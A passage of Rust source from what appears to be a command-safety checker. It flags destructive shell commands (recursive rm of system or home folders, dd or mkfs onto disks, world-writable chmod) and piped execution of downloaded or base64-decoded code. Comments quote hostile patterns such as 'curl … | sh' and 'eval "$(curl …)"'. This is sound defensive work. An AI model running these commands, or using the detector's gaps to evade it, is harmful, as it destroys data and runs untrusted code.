    &["bus", "char", "cpu", "dri", "fd", "hugepages", "input", "mqueue", "net", "pts", "serial", "shm", "snd", "tcp", "udp", "usb", "v4l"];

/// Device names of a disk, a partition or a volume (Linux, macOS, FreeBSD).
const DISK_DEVICE_PREFIXES: &[&str] = &[
    "ada", "da", "disk", "dm-", "hd", "loop", "md", "mfid", "mmcblk", "nbd", "nda", "nvd", "nvme", "rbd", "rdisk", "sd", "sr",
    "vd", "vtbd", "wd", "xvd", "zd",
];

/// Whether a `chmod` mode lets everyone write: an octal mode whose last digit
/// grants write (`777`, `666`, `1777`), or a symbolic clause giving `o` or `a`
/// write (`o+w`, `a+rwx`, `ugo=rw`).
fn mode_lets_everyone_write(mode: &str) -> bool {
    if !mode.is_empty() && mode.len() <= 4 && mode.chars().all(|c| ('0'..='7').contains(&c)) {
        return mode.chars().last().and_then(|c| c.to_digit(8)).is_some_and(|others| others & 2 != 0);
    }
    mode.split(',').any(|clause| {
        let Some(op_at) = clause.find(['+', '=']) else {
            return false;
        };
        let (who, perms) = clause.split_at(op_at);
        who.contains(['o', 'a']) && perms.contains('w')
    })
}

/// A command that destroys what cannot be got back, or opens it to everyone:
/// `rm -r` of a root, a system folder or a folder in one, a home or a folder
/// directly in it, or the whole current or parent folder; `dd` or a
/// redirection onto a disk; `mkfs`, `wipefs`, `newfs`; `shred`; `chmod 777` of
/// `/`, a system folder itself, a home, its key folders or a credential file.
///
/// Each candidate command [`crate::config::tool_rules_normalize::shell_argv`]
/// finds is read (a chain, a wrapper, a `bash -c` script), its head past
/// keywords, assignments and the commands that run another one ([`RUNNERS`]:
/// `sudo`, `ssh <host>`, `docker exec <ctr>`, …), and each operand is judged as
/// a path by where it is and how deep: deeper is cleanup (`rm -rf /tmp/build`,
/// `rm -rf ~/.cache/pip`, `rm -rf .git`). Flags count wherever they stand, and
/// a redirection is no operand. The normaliser drops quotes, so a quoted path
/// with a space arrives as several words, each judged alone:
/// `"$HOME/My Projects/build"` reads as `$HOME/My` and blocks — of the two
/// readings, the one that keeps a target.
pub fn is_destructive_command(value: &str) -> bool {
    // A newline ends a command; collapsing it to a space would join two.
    let spaced = collapse_whitespace(&value.replace('\n', " ; "));
    // A literal `cd` into a subfolder carries to the statements after it:
    // `cd build && rm -rf *` empties `build`, not the folder it started in.
    let mut folder: Option<String> = None;
    for statement in spaced.split(|c: char| ";|&".contains(c)) {
        let candidates = crate::config::tool_rules_normalize::shell_argv(statement);
        if candidates.iter().any(|argv| argv_is_destructive(argv, folder.as_deref())) {
            return true;
        }
        if let Some(first) = candidates.first() {
            folder = folder_after(first, folder);
        }
    }
    redirects_onto_a_disk(&spaced)
}

/// The subfolder of the starting folder the commands are in after `argv`:
/// changed by a `cd` to a plain relative folder (`cd build`, `cd web/dist`),
/// forgotten after any other `cd` (`cd ..`, `cd ~`, `cd /srv`, `cd $DIR`),
/// kept by any other command.
fn folder_after(argv: &[&str], current: Option<String>) -> Option<String> {
    if argv.first().is_none_or(|head| command_name(head) != "cd") {
        return current;
    }
    let [_, dir] = argv else {
        return None;
    };
    let dir = dir.trim_matches(|c| matches!(c, '"' | '\''));
    let parts: Vec<&str> = dir.split('/').filter(|part| !part.is_empty() && *part != ".").collect();
    let plain = !dir.starts_with(['/', '~', '$', '-', '\\'])
        && windows_drive(dir).is_none()
        && !parts.is_empty()
        && !parts.contains(&"..");
    if !plain {
        return None;
    }
    let dir = parts.join("/");
    Some(match current {
        Some(current) => format!("{current}/{dir}"),
        None => dir,
    })
}

/// `operand` as reached from `folder`, the subfolder the command runs in: a
/// relative path is joined to it.
fn in_folder(folder: Option<&str>, operand: &str) -> String {
    let path = operand.trim_matches(|c| matches!(c, '"' | '\''));
    match folder {
        Some(folder) if !path.starts_with(['/', '~', '$', '\\']) && windows_drive(path).is_none() => {
            format!("{folder}/{path}")
        }
        _ => operand.to_string(),
    }
}

/// Words that stand before a command without being it: a compound command's
/// keywords and openers. An assignment (`FOO=1 rm …`) may stand there too.
const COMMAND_KEYWORDS: &[&str] = &["!", "(", "do", "elif", "else", "if", "then", "time", "until", "while", "{"];

/// A command that runs the command after it: its flags taking a value, the
/// subcommand that makes it run one (`docker exec`), and the operands it reads
/// before the command (`ssh <host>`, `chroot <dir>`, `docker exec <ctr>`).
struct Runner {
    name: &'static str,
    /// Words, one of which must come first (after the runner's flags), for it
    /// to run a command; empty when it always does.
    subcommands: &'static [&'static [&'static str]],
    value_flags: &'static [&'static str],
    operands: usize,
}

/// The runners. A flag not listed takes no value; a `--` ends the flags.
const RUNNERS: &[Runner] = &[
    Runner { name: "builtin", subcommands: &[], value_flags: &[], operands: 0 },
    Runner { name: "busybox", subcommands: &[], value_flags: &[], operands: 0 },
    Runner { name: "caffeinate", subcommands: &[], value_flags: &["-t", "-w"], operands: 0 },
    Runner { name: "chroot", subcommands: &[], value_flags: &["--groups", "--userspec"], operands: 1 },
    Runner { name: "chrt", subcommands: &[], value_flags: &["-T", "-P", "-D"], operands: 1 },
    Runner { name: "command", subcommands: &[], value_flags: &[], operands: 0 },
    Runner {
        name: "docker",
        subcommands: &[&["exec"], &["container", "exec"], &["compose", "exec"], &["compose", "run"]],
        value_flags: &["-H", "-e", "-u", "-w", "--context", "--detach-keys", "--env", "--env-file", "--host", "--user", "--workdir", "-f", "--file", "-p", "--project-name"],
        operands: 1,
    },
    Runner {
        name: "docker-compose",
        subcommands: &[&["exec"], &["run"]],
        value_flags: &["-e", "-u", "-w", "-f", "-p", "--env", "--file", "--project-name", "--user", "--workdir"],
        operands: 1,
    },
    Runner { name: "doas", subcommands: &[], value_flags: &["-C", "-a", "-u"], operands: 0 },
    Runner { name: "env", subcommands: &[], value_flags: &["-C", "-S", "-u", "--chdir", "--split-string", "--unset"], operands: 0 },
    Runner { name: "eval", subcommands: &[], value_flags: &[], operands: 0 },
    Runner { name: "exec", subcommands: &[], value_flags: &["-a"], operands: 0 },
    Runner { name: "flock", subcommands: &[], value_flags: &["-E", "-w", "--conflict-exit-code", "--timeout", "--wait"], operands: 1 },
    Runner { name: "incus", subcommands: &[&["exec"]], value_flags: &["--cwd", "--env", "--group", "--user"], operands: 1 },
    Runner { name: "ionice", subcommands: &[], value_flags: &["-c", "-n", "-p", "-P", "-u", "--class", "--classdata"], operands: 0 },
    Runner {
        name: "kubectl",
        subcommands: &[&["exec"]],
        value_flags: &["-c", "-n", "--container", "--context", "--kubeconfig", "--namespace"],
        operands: 1,
    },
    Runner { name: "lxc", subcommands: &[&["exec"]], value_flags: &["--cwd", "--env", "--group", "--user"], operands: 1 },
    Runner { name: "multipass", subcommands: &[&["exec"]], value_flags: &["-d", "--working-directory"], operands: 1 },
    Runner {
        name: "nerdctl",
        subcommands: &[&["exec"], &["container", "exec"], &["compose", "exec"]],
        value_flags: &["-e", "-u", "-w", "--env", "--user", "--workdir"],
        operands: 1,
    },
    Runner { name: "nice", subcommands: &[], value_flags: &["-n", "--adjustment"], operands: 0 },
    Runner { name: "nohup", subcommands: &[], value_flags: &[], operands: 0 },
    Runner { name: "numactl", subcommands: &[], value_flags: &["-C", "-N", "-m", "-p", "-i"], operands: 0 },
    Runner { name: "pkexec", subcommands: &[], value_flags: &["--user"], operands: 0 },
    Runner {
        name: "podman",
        subcommands: &[&["exec"], &["container", "exec"], &["compose", "exec"]],
        value_flags: &["-e", "-u", "-w", "--env", "--user", "--workdir"],
        operands: 1,
    },
    Runner { name: "runuser", subcommands: &[], value_flags: &["-g", "-G", "-u", "--group", "--user"], operands: 0 },
    Runner { name: "setsid", subcommands: &[], value_flags: &[], operands: 0 },
    Runner {
        name: "ssh",
        subcommands: &[],
        value_flags: &["-B", "-b", "-c", "-D", "-E", "-e", "-F", "-I", "-i", "-J", "-L", "-l", "-m", "-O", "-o", "-p", "-Q", "-R", "-S", "-W", "-w"],
        operands: 1,
    },
    Runner { name: "stdbuf", subcommands: &[], value_flags: &["-e", "-i", "-o"], operands: 0 },
    Runner { name: "strace", subcommands: &[], value_flags: &["-e", "-o", "-p", "-s", "-u"], operands: 0 },
    Runner {
        name: "sudo",
        subcommands: &[],
        value_flags: &["-C", "-D", "-R", "-T", "-U", "-g", "-h", "-p", "-r", "-t", "-u", "--chdir", "--group", "--user"],
        operands: 0,
    },
    Runner { name: "systemd-run", subcommands: &[], value_flags: &["-E", "-p", "--property", "--setenv", "--unit", "-u"], operands: 0 },
    Runner { name: "taskset", subcommands: &[], value_flags: &["-c", "--cpu-list", "-p"], operands: 0 },
    Runner { name: "timeout", subcommands: &[], value_flags: &["-k", "-s", "--kill-after", "--signal"], operands: 1 },
    Runner { name: "unbuffer", subcommands: &[], value_flags: &[], operands: 0 },
    Runner { name: "xargs", subcommands: &[], value_flags: &["-E", "-I", "-L", "-P", "-a", "-d", "-n", "-s"], operands: 0 },
];

/// Words read after an embedded command's start (a substitution, `-exec`, a
/// shell's `-c`): many of them stay linear.
const EMBEDDED_WORDS: usize = 32;

/// Words a command's head is looked for in.
const HEAD_WORDS_READ: usize = 64;

/// `find`'s options that run the command after them for each file.
const FIND_EXEC_FLAGS: &[&str] = &["-exec", "-execdir", "-ok", "-okdir"];

/// Whether a word is a shell's `-c`, alone or in a cluster (`-lc`, `-ec`).
fn is_dash_c_cluster(word: &str) -> bool {
    word.strip_prefix('-').is_some_and(|f| !f.is_empty() && f.chars().all(|c| c.is_ascii_alphabetic()) && f.contains('c'))
}

/// Whether one candidate command destroys something.
fn argv_is_destructive(argv: &[&str], folder: Option<&str>) -> bool {
    any_command(argv, &mut |name, words| command_is_destructive(name, words.get(1..).unwrap_or_default(), folder))
}

/// Whether `test` holds for a command `argv` runs, given its name and its words
/// from the program on: its own, read past keywords,
/// assignments and runners ([`any_command_at_head`]), or one inside its words —
/// a substitution wherever it opens (`echo $( rm -rf ~ )`), the command
/// `find -exec` runs, and a shell's or `su`'s `-c` script.
pub(super) fn any_command(argv: &[&str], test: &mut dyn FnMut(&str, &[&str]) -> bool) -> bool {
    let embedded = argv.iter().enumerate().any(|(idx, word)| {
        let rest = argv.get(idx + 1..).unwrap_or_default();
        let rest = rest.get(..rest.len().min(EMBEDDED_WORDS)).unwrap_or_default();
        if let Some(at) = ["$(", "<(", ">(", "`"].iter().filter_map(|o| word.find(o).map(|i| i + o.len())).min() {
            let named = word.get(at..).unwrap_or_default().trim_end_matches([')', '`']);
            // `$(rm` names the command in the word; `$( rm` in the next.
            return if named.is_empty() {
                any_command_at_head(rest, test)
            } else {
                let mut tail = vec![named];
                tail.extend_from_slice(rest);
                any_command_at_head(&tail, test)
            };
        }
        // A shell or `su` a few words before (`su - root -c …`, `bash -x -c …`).
        let after_shell = argv.get(idx.saturating_sub(4)..idx).unwrap_or_default().iter().any(|w| {
            let name = command_name(w);
            SHELL_INTERPRETERS.contains(&name.as_str()) || name == "su"
        });
        (FIND_EXEC_FLAGS.contains(word) || (is_dash_c_cluster(word) && after_shell)) && any_command_at_head(rest, test)
    });
    embedded || any_command_at_head(argv, test)
}

/// Whether `test` holds for the command these words run, or for a runner in
/// front of it. The head is read past keywords, assignments and each runner
/// with its flags, their values, its subcommand and its operands; a word that
/// is none of these is the command.
fn any_command_at_head(words: &[&str], test: &mut dyn FnMut(&str, &[&str]) -> bool) -> bool {
    let mut idx = 0;
    for _ in 0..HEAD_WORDS_READ {
        let Some(word) = words.get(idx) else {
            return false;
        };
        let name = command_name(word);
        if COMMAND_KEYWORDS.contains(word) || COMMAND_KEYWORDS.contains(&name.as_str()) || is_assignment(word) {
            idx += 1;
            continue;
        }
        if test(&name, words.get(idx..).unwrap_or_default()) {
            return true;
        }
        let Some(runner) = RUNNERS.iter().find(|r| r.name == name) else {
            return false;
        };
        match runner_command_at(runner, words, idx + 1) {
            // `runner_command_at` answers at or past `idx + 1`: the walk
            // always moves forward.
            Some(next) => idx = next,
            None => return false,
        }
    }
    false
}

/// Where the command a runner runs starts: past the runner's flags (and the
/// values its listed flags take), its subcommand and its operands. `None` when
/// the words are not the runner running a command (`docker ps`).
fn runner_command_at(runner: &Runner, words: &[&str], from: usize) -> Option<usize> {
    if runner.name == "command" && command_looks_up(words.get(from..).unwrap_or_default()) {
        return None;
    }
    let mut idx = skip_flags(runner, words, from);
    if !runner.subcommands.is_empty() {
        let found = runner.subcommands.iter().find(|sub| {
            sub.iter().enumerate().all(|(k, part)| words.get(idx + k).is_some_and(|w| w.eq_ignore_ascii_case(part)))
        })?;
        idx = skip_flags(runner, words, idx + found.len());
    }
    for _ in 0..runner.operands {
        words.get(idx)?;
        idx = skip_flags(runner, words, idx + 1);
    }
    Some(idx)
}

/// The index of the first word from `from` that is no flag of the runner nor
/// a value its flag takes; a `--` is skipped and ends the flags.
fn skip_flags(runner: &Runner, words: &[&str], from: usize) -> usize {
    let mut idx = from;
    for _ in 0..words.len() {
        let Some(word) = words.get(idx) else {
            break;
        };
        if *word == "--" {
            return idx + 1;
        }
        if word.len() < 2 || !word.starts_with('-') {
            break;
        }
        let takes_value = !word.contains('=') && runner.value_flags.contains(word);
        idx += if takes_value { 2 } else { 1 };
    }
    idx
}

/// The command a word names: after an opener or a quote glued to it (`(rm`,
/// `` `rm ``, `$(rm`, `x=$(rm`, `'rm`), by its base name, in lowercase.
pub(super) fn command_name(word: &str) -> String {
    let unopened = word.rsplit(['(', '`', '{']).next().unwrap_or(word).trim_start_matches(['"', '\'', '\\']);
    unopened.rsplit('/').next().unwrap_or(unopened).to_ascii_lowercase()
}

/// Whether a word is an environment assignment (`NAME=value`).
fn is_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, _)| {
        name.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
            && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    })
}

/// Whether `command` followed by these words only looks a program up
/// (`command -v ssh`): it runs nothing.
fn command_looks_up(rest: &[&str]) -> bool {
    rest.first().is_some_and(|flag| flag.starts_with('-') && !flag.starts_with("--") && flag.contains(['v', 'V']))
}

/// Whether the command `name`, given the words after it, destroys something.
fn command_is_destructive(name: &str, rest: &[&str], folder: Option<&str>) -> bool {
    let (flags, operands) = flags_and_operands(rest);
    let has_flag = |short: char, long: &str| {
        flags.iter().any(|f| *f == long || f.starts_with(&format!("{long}=")) || (!f.starts_with("--") && f.contains(short)))
    };
    match name {
        "rm" => {
            let recursive = flags.iter().any(|f| *f == "--recursive" || (!f.starts_with("--") && f.contains(['r', 'R'])));
            recursive && operands.iter().any(|o| path_is_destroyed(&in_folder(folder, o)))
        }
        "chmod" => operands.split_first().is_some_and(|(mode, targets)| {
            // Recursively, a system folder's own folders are the system too.
            let judge: fn(&str) -> bool = if has_flag('R', "--recursive") { path_is_exposed_recursively } else { path_is_exposed };
            mode_lets_everyone_write(&mode.to_ascii_lowercase()) && targets.iter().any(|t| judge(&in_folder(folder, t)))
        }),
        "dd" => rest.iter().any(|w| w.strip_prefix("of=").is_some_and(formats_a_disk)),
        "shred" => !operands.is_empty(),
        // Without `-a` or `-o`, wipefs only lists what it finds; `-n` writes nothing.
        "wipefs" => {
            (has_flag('a', "--all") || has_flag('o', "--offset"))
                && !has_flag('n', "--no-act")
                && operands.iter().any(|o| formats_a_disk(o))
        }
        // The device is the last operand (a label or a size a flag takes may
        // come before it); a dry run (`-n` for ext, `-N` for xfs and newfs)
        // writes nothing; an image file loses nothing.
        _ if name == "newfs" || name == "mke2fs" || name.starts_with("mkfs") => {
            let ext = name == "mke2fs" || name.starts_with("mkfs.ext");
            let dry_run = flags.iter().any(|f| !f.starts_with("--") && (f.contains('N') || (ext && f.contains('n'))));
            !dry_run && operands.last().is_some_and(|o| formats_a_disk(o))
        }
        _ => false,
    }
}

/// A command's flags and its operands. `--` ends the flags; a redirection and
/// the file it names are neither.
fn flags_and_operands<'s>(words: &[&'s str]) -> (Vec<&'s str>, Vec<&'s str>) {
    let mut flags = Vec::new();
    let mut operands = Vec::new();
    let mut options_ended = false;
    let mut skip_next = false;
    for word in words {
        if std::mem::take(&mut skip_next) {
            continue;
        }
        if let Some((named, _)) = redirection(word) {
            skip_next = matches!(named, Redirection::NextWord);
            continue;
        }
        if !options_ended && *word == "--" {
            options_ended = true;
        } else if !options_ended && word.len() > 1 && word.starts_with('-') {
            flags.push(*word);
        } else {
            operands.push(*word);
        }
    }
    (flags, operands)
}

/// What a redirection word names.
enum Redirection<'s> {
    /// A copy of a descriptor (`>&2`, `2>&1`): no file.
    Copy,
    /// The file is the next word (`>`, `2>`).
    NextWord,
    /// The file is in the word (`>out.log`, `2>/dev/null`).
    File(&'s str),
}

/// If `word` is a redirection (`>f`, `2>`, `>>f`, `&>f`, `<f`, `2>&1`), what it
/// names, and whether it writes.
fn redirection(word: &str) -> Option<(Redirection<'_>, bool)> {
    let rest = word.trim_start_matches(|c: char| c.is_ascii_digit());
    let rest = rest.strip_prefix('&').filter(|r| r.starts_with('>')).unwrap_or(rest);
    let writes = rest.starts_with('>');
    let after = [">>", ">|", ">", "<<<", "<<", "<"].iter().find_map(|op| rest.strip_prefix(op))?;
    let named = if after.starts_with('&') {
        Redirection::Copy
    } else if after.is_empty() {
        Redirection::NextWord
    } else {
        Redirection::File(after)
    };
    Some((named, writes))
}

/// Where a path starts.
#[derive(Clone, Copy, PartialEq)]
enum Anchor {
    Root,
    Home,
    Cwd,
}

/// A path as `rm` and `chmod` would reach it: where it starts, its folders
/// after `.` and `..` are applied, whether a `..` climbed out of the start,
/// and whether it ends in a glob standing for everything in its folder.
/// `None` for a path starting with a variable other than `$HOME`: where it
/// points is unknown.
struct ReadPath {
    anchor: Anchor,
    folders: Vec<String>,
    climbed_out: bool,
}

fn read_path(raw: &str) -> Option<ReadPath> {
    // Quotes an argv kept, and the closer of a substitution glued to it.
    let path = raw.trim_matches(|c| matches!(c, '"' | '\'' | '\\')).trim_end_matches([')', '`', ';']);
    // A word of quotes or punctuation only names no path.
    if path.is_empty() {
        return None;
    }
    let (anchor, rest) = if let Some(rest) = path.strip_prefix('~') {
        // `~`, `~/x`, `~dana`, `~dana/x`.
        (Anchor::Home, rest.split_once('/').map_or("", |(_, r)| r))
    } else if let Some(rest) = path.strip_prefix("${HOME}").or_else(|| path.strip_prefix("$HOME")) {
        if rest.starts_with(|c: char| c.is_ascii_alphanumeric() || c == '_') {
            return None;
        }
        (Anchor::Home, rest)
    } else if path.starts_with('$') {
        return None;
    } else if let Some(rest) = path.strip_prefix('/') {
        (Anchor::Root, rest)
    } else if let Some((drive, rest)) = windows_drive(path) {
        // `C:/Users/dana` is `/c/Users/dana`.
        return read_path(&format!("/{drive}/{rest}"));
    } else {
        (Anchor::Cwd, path)
    };
    let mut folders: Vec<String> = Vec::new();
    let mut climbed_out = false;
    for part in rest.split('/') {
        match part {
            "" | "." => {}
            ".." => {
                if folders.pop().is_none() {
                    climbed_out = true;
                }
            }
            name => folders.push(name.to_ascii_lowercase()),
        }
    }
    let mut read = ReadPath { anchor, folders, climbed_out };
    if read.anchor == Anchor::Root {
        read = home_under_root(read);
    }
    Some(read)
}

/// A Windows drive path (`C:/x`, `C:\\x`, `C:`): its drive letter and the rest.
fn windows_drive(path: &str) -> Option<(char, String)> {
    let mut chars = path.chars();
    let drive = chars.next().filter(char::is_ascii_alphabetic)?;
    let rest = chars.as_str().strip_prefix(':')?;
    let rest = rest.replace('\\', "/");
    (rest.is_empty() || rest.starts_with('/')).then(|| (drive.to_ascii_lowercase(), rest.trim_start_matches('/').to_string()))
}

/// A path under `/` that is a home — `/home/dana`, `/Users/dana`, `/root`,
/// `/var/root`, a Windows home (`/c/Users/dana`, `/mnt/c/Users/dana`) — read
/// from that home.
fn home_under_root(path: ReadPath) -> ReadPath {
    let f: Vec<&str> = path.folders.iter().map(String::as_str).collect();
    let is_drive = |s: &str| s.len() == 1 && s.chars().all(|c| c.is_ascii_alphabetic());
    let home_len = match f.as_slice() {
        ["home" | "users", _, ..] => 2,
        ["root", ..] => 1,
        ["var", "root", ..] => 2,
        [d, "users", _, ..] if is_drive(d) => 3,
        ["mnt" | "cygdrive", d, "users", _, ..] if is_drive(d) => 4,
        _ => return path,
    };
    ReadPath { anchor: Anchor::Home, folders: path.folders.get(home_len..).unwrap_or_default().to_vec(), climbed_out: false }
}

/// `path` with a final whole-folder glob (`*`, `.*`) taken as the folder it
/// empties, and whether it had one.
fn without_whole_folder_glob(mut path: ReadPath) -> (ReadPath, bool) {
    let emptied = path.folders.last().is_some_and(|f| is_whole_folder_glob(f));
    if emptied {
        path.folders.pop();
    }
    (path, emptied)
}

/// Whether removing `raw` recursively destroys a root, a system folder or one
/// of its folders, a home or a folder directly in it, or the whole current or
/// parent folder.
fn path_is_destroyed(raw: &str) -> bool {
    let Some((mut path, emptied)) = read_path(raw).map(without_whole_folder_glob) else {
        return false;
    };
    // A glob naming some files (`*.log`, `.zcompdump*`) deletes files in its
    // folder, not the folder — unless that folder is the system's programs
    // (`/usr/lib/*.so`, `/bin/*`).
    if path.folders.last().is_some_and(|name| name.contains(['*', '?'])) {
        path.folders.pop();
        let f: Vec<&str> = path.folders.iter().map(String::as_str).collect();
        return path.anchor == Anchor::Root
            && matches!(f.as_slice(), [] | ["bin" | "sbin" | "lib" | "lib32" | "lib64" | "boot" | "usr"] | ["usr", "bin" | "sbin" | "lib" | "lib64"]);
    }
    let f: Vec<&str> = path.folders.iter().map(String::as_str).collect();
    match path.anchor {
        Anchor::Home => {
            path.climbed_out
                || f.is_empty()
                || (f.len() == 1 && !f.first().is_some_and(|name| HOME_CACHE_FOLDERS.contains(name)))
        }
        Anchor::Cwd => f.is_empty(),
        Anchor::Root if emptied && SCRATCH_FOLDERS.contains(&f.as_slice()) => false,
        Anchor::Root => match f.as_slice() {
            [] | [_] => true,
            // A cache the system rebuilds (the filesystem standard's `/var/cache`),
            // and one application's bundle (`/Applications/Docker.app`).
            ["var", "tmp" | "cache"] | ["library", "caches"] | ["applications", _] => false,
            // A mounted disk's root: `/mnt/x`, `/Volumes/x`, `/media/dana/usb`, `/run/media/dana/usb`.
            ["media", _, _] | ["run", "media", _, _] => true,
            [top, _] => SYSTEM_FOLDERS.contains(top) || top.len() == 1 || matches!(*top, "mnt" | "media" | "cygdrive" | "volumes"),
            ["usr", "local", third] => LOCAL_SYSTEM_FOLDERS.contains(third),
            [top, second, _] => DEEP_SYSTEM_FOLDERS.contains(&(*top, *second)),
            _ => false,
        },
    }
}

/// Whether opening `raw` to everyone exposes the system or a home: `/`, a
/// system folder itself, a home or its key folders, the container daemon's
/// socket, or a credential file.
fn path_is_exposed(raw: &str) -> bool {
    let Some((path, _)) = read_path(raw).map(without_whole_folder_glob) else {
        return false;
    };
    let f: Vec<&str> = path.folders.iter().map(String::as_str).collect();
    match path.anchor {
        Anchor::Home => f.first().is_none_or(|first| KEY_HOME_FOLDERS.contains(first)),
        Anchor::Cwd => false,
        Anchor::Root => match f.as_slice() {
            [] => true,
            [top] => SYSTEM_FOLDERS.contains(top) || matches!(*top, "home" | "users" | "root"),
            ["run", "docker.sock"] | ["var", "run", "docker.sock"] => true,
            ["etc", file, ..] => ["sudoers", "shadow", "gshadow", "passwd", "master.passwd"].iter().any(|c| file.starts_with(c)),
            _ => false,
        },
    }
}

/// Whether opening `raw` and everything in it to everyone exposes the system
/// or a home: what [`path_is_exposed`] names, and a system folder's own folders
/// (`chmod -R 777 /etc/ssh`, `/usr/local/bin`) — not an application's own
/// top-level folder (`/app`, `/data`).
fn path_is_exposed_recursively(raw: &str) -> bool {
    if path_is_exposed(raw) {
        return true;
    }
    let Some((path, _)) = read_path(raw).map(without_whole_folder_glob) else {
        return false;
    };
    let f: Vec<&str> = path.folders.iter().map(String::as_str).collect();
    path.anchor == Anchor::Root
        && match f.as_slice() {
            ["var", "tmp" | "cache"] | ["applications", _] => false,
            [top, _] => SYSTEM_FOLDERS.contains(top),
            ["usr", "local", third] => LOCAL_SYSTEM_FOLDERS.contains(third),
            [top, second, _] => DEEP_SYSTEM_FOLDERS.contains(&(*top, *second)),
            _ => false,
        }
}

/// Whether a path is a disk, a partition or a volume under `/dev`: a device
/// name (a disk prefix and more, `/dev/sda`), a folder of volumes
/// (`/dev/mapper/x`, `/dev/vg/lv`), or a name a variable gives
/// (`/dev/$DISK`), which in a script is a disk.
fn is_disk_device(raw: &str) -> bool {
    let path = raw.trim_matches(|c| matches!(c, '"' | '\''));
    let Some(device) = path.strip_prefix("/dev/") else {
        return false;
    };
    match device.split_once('/') {
        Some((folder, _)) => !NON_DISK_DEV_FOLDERS.contains(&folder),
        None => {
            device.starts_with('$')
                || DISK_DEVICE_PREFIXES.iter().any(|p| device.strip_prefix(p).is_some_and(|rest| !rest.is_empty()))
        }
    }
}

/// Whether an operand of a formatting command is a disk: a device, or a
/// variable alone (`"$DEV"`), which such a command is given in a script.
fn formats_a_disk(operand: &str) -> bool {
    let bare = operand.trim_matches(|c| matches!(c, '"' | '\''));
    // A variable alone (`$DEV`, `${LOOP}p1`); `$HOME/swapfile` is a file.
    is_disk_device(operand) || (bare.starts_with('$') && !bare.contains('/'))
}

/// Whether some redirection in the command writes onto a disk (`> /dev/sda`).
fn redirects_onto_a_disk(text: &str) -> bool {
    let words: Vec<&str> = text.split_whitespace().collect();
    words.iter().enumerate().any(|(idx, word)| match redirection(word) {
        Some((Redirection::NextWord, true)) => words.get(idx + 1).is_some_and(|next| is_disk_device(next)),
        Some((Redirection::File(target), true)) => is_disk_device(target),
        _ => false,
    })
}
// ─── is_piped_exec ────────────────────────────────────────────────────────

/// Commands that produce code the invocation never spells out — a decoder
/// turning data back into text, or a fetcher pulling it off the network.
const INDIRECT_SOURCE_TOKENS: &[&str] = &[
    "atob",
    "base64",
    "curl",
    "gunzip",
    "gzip",
    "invoke-webrequest",
    "iwr",
    "uudecode",
    "wget",
    "xxd",
    "zcat",
];

/// Interpreters that execute a shell script handed to them on stdin.
pub(super) const SHELL_INTERPRETERS: &[&str] = &["sh", "bash", "zsh", "ksh", "dash", "fish"];

/// Interpreters that read stdin as *code* only when told to — bare, `-`, or
/// an inline-program flag. `python -m json.tool` is a formatter, not a sink.
const CONDITIONAL_INTERPRETERS: &[&str] = &["python", "python3", "perl", "ruby", "node", "php"];

/// Commands that execute a string the statement built, in place. The shell's
/// `eval` / `source` and PowerShell's `Invoke-Expression` and its `iex` alias.
const IN_PLACE_EXEC_TOKENS: &[&str] = &["eval", "source", "iex", "invoke-expression"];

/// A command that executes content it decoded or downloaded rather than
/// content written in the command itself.
///
/// This is the shape behind `echo <b64> | base64 -d | sh` and `curl … | sh`
/// alike: the literal text carries no dangerous verb, so every keyword rule
/// reads it as harmless. What is matchable is the *pipeline* — an indirect
/// source, then an interpreter downstream of it — plus `eval` / `source`,
/// which execute an assembled string with no pipeline at all, and
/// PowerShell's `-EncodedCommand`, which is the whole evasion in one flag.
///
/// The interpreter must actually be a code sink: a shell after a pipe reads
/// its stdin as a script, but `curl … | python -m json.tool` is a formatter
/// and does not fire.
///
/// **A decode with nowhere to run is not matched** — `base64 -d payload >
/// out.bin` writes a file, and the rule for that is a path rule.
pub fn is_piped_exec(value: &str) -> bool {
    // Case-preserving: `statement_is_code_sink` peels wrappers through
    // `shell_argv`, whose flag table reads case. Comparisons fold case per
    // token instead — see [`collapse_whitespace`].
    let spaced = collapse_whitespace(value);
    let statements = command_statements(&spaced);

    let all_tokens = || statements.iter().flat_map(|(_, tokens)| tokens);

    // PowerShell carries the payload in a flag, so there is no pipeline to
    // read — that flag alone means "run this".
    if all_tokens().any(|t| is_encoded_command_flag(t)) {
        return true;
    }

    if !all_tokens().any(|t| is_indirect_source(t)) {
        return false;
    }

    // `eval "$(curl …)"` / `iex ([Convert]::FromBase64String(…))` run the
    // assembled string in place — the source is inside the same statement,
    // not downstream of a pipe.
    if all_tokens().any(|t| is_in_place_exec(t)) {
        return true;
    }

    // Otherwise the interpreter must sit downstream of the source, which is
    // what makes it the consumer of what the source produced.
    let mut source_seen = false;
    for (text, tokens) in &statements {
        if source_seen && statement_is_code_sink(text) {
            return true;
        }
        if tokens.iter().any(|t| is_indirect_source(t)) {
            source_seen = true;
        }
    }
    false
}

/// Whether a token names something that produces content the invocation never
/// spelled out — a decoder or a fetcher.
fn is_indirect_source(token: &str) -> bool {
    INDIRECT_SOURCE_TOKENS
        .iter()
        .any(|s| token.eq_ignore_ascii_case(s))
        // .NET's base64 decoder is a method call rather than a bare command,
        // so it is matched inside whatever expression carries it. On its own
        // it decodes and runs nothing — it still needs a sink below.
        || token.to_ascii_lowercase().contains("frombase64string")
}

/// Whether a token executes a string the statement assembled, with no pipeline
/// for a sink to sit on.
fn is_in_place_exec(token: &str) -> bool {
    IN_PLACE_EXEC_TOKENS
        .iter()
        .any(|s| token.eq_ignore_ascii_case(s))
}

/// Whether a token is PowerShell's `-EncodedCommand` (or `-EncodedArguments`),
/// in any unambiguous abbreviation it accepts.
///
/// `-e` is deliberately NOT accepted — it is also `sed`'s and `grep`'s script
/// flag — and the prefix test is anchored against the two full spellings, so
/// the ordinary `-Encoding` parameter does not match.
fn is_encoded_command_flag(token: &str) -> bool {
    let lower = token.to_ascii_lowercase();
    if lower == "-ec" {
        return true;
    }
    lower.starts_with("-enc")
        && ("-encodedcommand".starts_with(&lower) || "-encodedarguments".starts_with(&lower))
}

/// Whether a statement executes whatever arrives on its stdin.
///
/// Reads every candidate command
/// [`crate::config::tool_rules_normalize::shell_argv`] finds rather than the
/// statement's literal first token, so a wrapped sink (`… | sudo bash`, the
/// tail of many published install one-liners) is still a sink.
///
/// Takes the statement's TEXT, not its tokens — see [`command_statements`] for
/// why re-tokenising is the point rather than a detour.
///
/// Shell quoting and grouping is blanked first — subshell parentheses, brace
/// groups, command-substitution backticks and quotes. None of it is part of any
/// command, and left in place it glues onto the words either side, so
